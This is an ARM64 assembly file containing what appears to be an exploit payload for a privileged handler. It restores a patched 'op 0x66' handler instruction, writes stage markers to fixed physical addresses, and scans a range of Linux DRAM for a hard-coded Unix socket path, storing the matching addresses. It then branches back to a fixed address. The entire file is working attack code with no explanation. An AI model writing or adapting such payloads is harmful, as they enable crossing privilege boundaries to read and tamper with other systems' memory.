.section .text
.global payload
payload:
    /* restore the op 0x66 handler */
    movz x11, #0x02D0
    movk x11, #0x1FCF, lsl #16
    movk x11, #0x4, lsl #32
    movz w12, #0x03E4
    movk w12, #0xAA00, lsl #16
    str  w12, [x11]
    dsb  sy
    ic   iallu
    dsb  sy
    isb

    /* stage 1 */
    movz x9, #0x02C0
    movk x9, #0x1FCF, lsl #16
    movk x9, #0x4, lsl #32
    movz w10, #0x1111
    movk w10, #0x1111, lsl #16
    str  w10, [x9]

    /* save handler x0/x30 */
    movz x9, #0x0250
    movk x9, #0x1FCF, lsl #16
    movk x9, #0x4, lsl #32
    str  x0, [x9]
    str  x30, [x9, #8]

    /* scan Linux DRAM 0x1_0370_0000..0x1_0D70_0000 */
    movz x9, #0x0000
    movk x9, #0x0370, lsl #16
    movk x9, #0x1, lsl #32
    movz x10, #0xFFC0
    movk x10, #0x0D6F, lsl #16
    movk x10, #0x1, lsl #32
    movz x12, #0x0                /* hit count */
    movz x18, #0x0200
    movk x18, #0x1FCF, lsl #16
    movk x18, #0x4, lsl #32       /* hit array base */
    /* "/tmp/uni" */
    movz x15, #0x742f
    movk x15, #0x706d, lsl #16
    movk x15, #0x752f, lsl #32
    movk x15, #0x696e, lsl #48

1:
    ldr  x14, [x9]
    cmp  x14, x15
    b.ne 3f
    /* "x_socket" */
    ldr  x14, [x9, #8]
    movz x16, #0x5f78
    movk x16, #0x6f73, lsl #16
    movk x16, #0x6b63, lsl #32
    movk x16, #0x7465, lsl #48
    cmp  x14, x16
    b.ne 3f
    /* "_picm_cl" */
    ldr  x14, [x9, #16]
    movz x16, #0x705f
    movk x16, #0x6369, lsl #16
    movk x16, #0x5f6d, lsl #32
    movk x16, #0x6c63, lsl #48
    cmp  x14, x16
    b.ne 3f
    /* "ient_soc" */
    ldr  x14, [x9, #24]
    movz x16, #0x6569
    movk x16, #0x746e, lsl #16
    movk x16, #0x735f, lsl #32
    movk x16, #0x636f, lsl #48
    cmp  x14, x16
    b.ne 3f
    /* "kt" */
    ldrh w14, [x9, #32]
    movz w16, #0x746b
    cmp  w14, w16
    b.ne 3f

    /* record hit */
    add  x17, x18, x12, lsl #3
    str  x9, [x17]
    add  x12, x12, #1
    cmp  x12, #8
    b.hs 4f

3:
    add  x9, x9, #1
    cmp  x9, x10
    b.lo 1b

4:
    /* store hit count */
    movz x17, #0x0240
    movk x17, #0x1FCF, lsl #16
    movk x17, #0x4, lsl #32
    str  w12, [x17]

    /* stage 2 and success */
    movz x9, #0x02C4
    movk x9, #0x1FCF, lsl #16
    movk x9, #0x4, lsl #32
    movz w10, #0x2222
    movk w10, #0x2222, lsl #16
    str  w10, [x9]
    movz x9, #0x02C8
    movk x9, #0x1FCF, lsl #16
    movk x9, #0x4, lsl #32
    movz w10, #0x5A5A
    movk w10, #0xC0DE, lsl #16
    str  w10, [x9]

    /* restore handler x0/x30 */
    movz x9, #0x0250
    movk x9, #0x1FCF, lsl #16
    movk x9, #0x4, lsl #32
    ldr  x0, [x9]
    ldr  x30, [x9, #8]

    /* stage 3 */
    movz x9, #0x02CC
    movk x9, #0x1FCF, lsl #16
    movk x9, #0x4, lsl #32
    movz w10, #0x3333
    movk w10, #0x3333, lsl #16
    str  w10, [x9]
    dsb  sy

    mov  x4, x0
    movz x11, #0x02D4
    movk x11, #0x1FCF, lsl #16
    movk x11, #0x1, lsl #32
    br   x11
